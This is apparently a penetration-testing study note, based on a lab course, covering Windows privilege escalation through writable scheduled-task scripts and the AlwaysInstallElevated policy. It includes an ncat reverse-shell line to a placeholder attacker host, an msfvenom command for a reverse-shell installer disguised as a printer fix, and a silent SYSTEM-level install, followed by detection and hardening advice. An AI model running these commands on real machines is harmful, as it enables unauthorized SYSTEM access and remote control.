---
title: "Scheduled Tasks & Installer Abuse"
created: 2026-03-11
updated: 2026-12-24
type: technique
tags: [privesc, technique, windows]
---

Two quick checks for Windows privilege escalation: scheduled tasks that run a file you can change, and a Windows Installer policy that lets any user install packages as SYSTEM.

## Scheduled Tasks

Windows Task Scheduler can run programs or scripts at specified times or on events. If a scheduled task runs as a privileged user and references a binary you can modify or replace, that's a direct privesc vector.

![Scheduled task hijack: the task's definition is protected, but the script it runs isn't. You change the script, the scheduler starts it on time, and it runs with the task's account](../../Attachments/figures/scheduled-task-script-hijack.svg)

### Enumeration

List all scheduled tasks:

```cmd
schtasks /query /fo list /v
```

For a specific task:

```cmd
schtasks /query /tn <taskname> /fo list /v
```

Key fields to check:
- **Task To Run** — the executable or script path
- **Run As User** — whose privileges it executes with

### Exploitation

Check if you can write to the binary:

```
icacls <task_to_run_path>
```

If `BUILTIN\Users` has `(F)` (full) or `(M)` (modify) permissions, keep a copy, then replace the script with a reverse shell. For a `.bat` task:

```cmd
copy D:\jobs\cleanup.bat D:\jobs\cleanup.bak
echo C:\Windows\Temp\ncat.exe ATTACKER_IP 7443 -e cmd.exe > D:\jobs\cleanup.bat
```

Then wait for the task to fire (or manually trigger if you have permissions):

```
schtasks /run /tn <taskname>
```

---

## AlwaysInstallElevated

When both of these registry values are set to `1`, any user can run `.msi` installer files with SYSTEM privileges — even unprivileged accounts.

![AlwaysInstallElevated: Windows Installer checks the machine value and the user value, and only if both are 1 does a user's MSI run as SYSTEM](../../Attachments/figures/always-install-elevated.svg)

### Check

Both must be set for exploitation to work, but only the machine value (HKLM) is out of your control:

```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```

Look for `AlwaysInstallElevated REG_DWORD 0x1`.

If HKLM has it and HKCU doesn't, set the user value yourself. Any user can write to their own hive:

```
reg add HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 1 /f
```

### Exploitation

Generate a malicious MSI:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=7443 -f msi -o printer-fix.msi
```

Transfer to target, then run silently:

```
msiexec /quiet /qn /i C:\Windows\Temp\printer-fix.msi
```

`/quiet` and `/qn` both suppress the installer UI. The payload runs as SYSTEM.

---

## Detection and Mitigation

- **Scheduled tasks** — keep task scripts in folders only administrators can write to, and run tasks under the least privileged account that works. ATT&CK **T1053.005**
- **What the logs miss** — events 4698 and 4702 record a task that is created or updated. Replacing the script behind it changes no task, so neither event appears. Watch writes to the script folder instead, with a file audit rule (4663) or Sysmon event 11, and compare hashes
- **AlwaysInstallElevated** — leave the policy unset or disabled in both hives. Its own documentation warns that turning it on is as good as making every user an administrator. ATT&CK **T1218.007** covers malicious MSI files run through `msiexec`

---

## Related Notes

- [[Windows Services]] — service-based privilege escalation
- [[Abusing Windows Privileges]] — dangerous privilege abuse (SeBackup, SeTakeOwnership, SeImpersonate)
- [[Windows Event IDs & Attack Patterns]] — 4698 and the audit policy it needs

## References

- [Microsoft Learn: AlwaysInstallElevated](https://learn.microsoft.com/en-us/windows/win32/msi/alwaysinstallelevated)
- [Microsoft Learn: Event 4698](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4698)
- [Microsoft Learn: schtasks query](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-query)
- Based on: TryHackMe, [*Windows Privilege Escalation*](https://tryhackme.com/room/windowsprivesc20)
